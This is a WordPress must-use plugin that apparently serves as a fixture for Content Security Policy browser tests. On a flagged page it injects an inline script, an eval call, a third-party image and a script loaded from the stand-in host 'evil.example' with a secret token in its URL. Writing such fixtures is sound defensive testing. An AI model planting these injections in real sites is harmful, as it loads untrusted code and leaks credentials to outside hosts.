<?php
// A must-use plugin for the browser tests: adds things to one page that a Content Security Policy should catch.
add_action( 'wp_footer', static function () {
	if ( ! isset( $_GET['hs_fixture'] ) ) { return; }
	echo '<script>window.hsInline = true;</script><script src="' . esc_url( home_url( '/hs-eval.js' ) ) . '"></script><script src="https://evil.example/x.js?token=secret"></script><img src="https://pics.example/a/b.png?user=7" alt="">';
} );
add_action( 'init', static function () {
	if ( false !== strpos( $_SERVER['REQUEST_URI'], '/hs-eval.js' ) ) { header( 'Content-Type: text/javascript' ); echo 'window.hsEval = eval( "true" );'; exit; }
}, 0 );
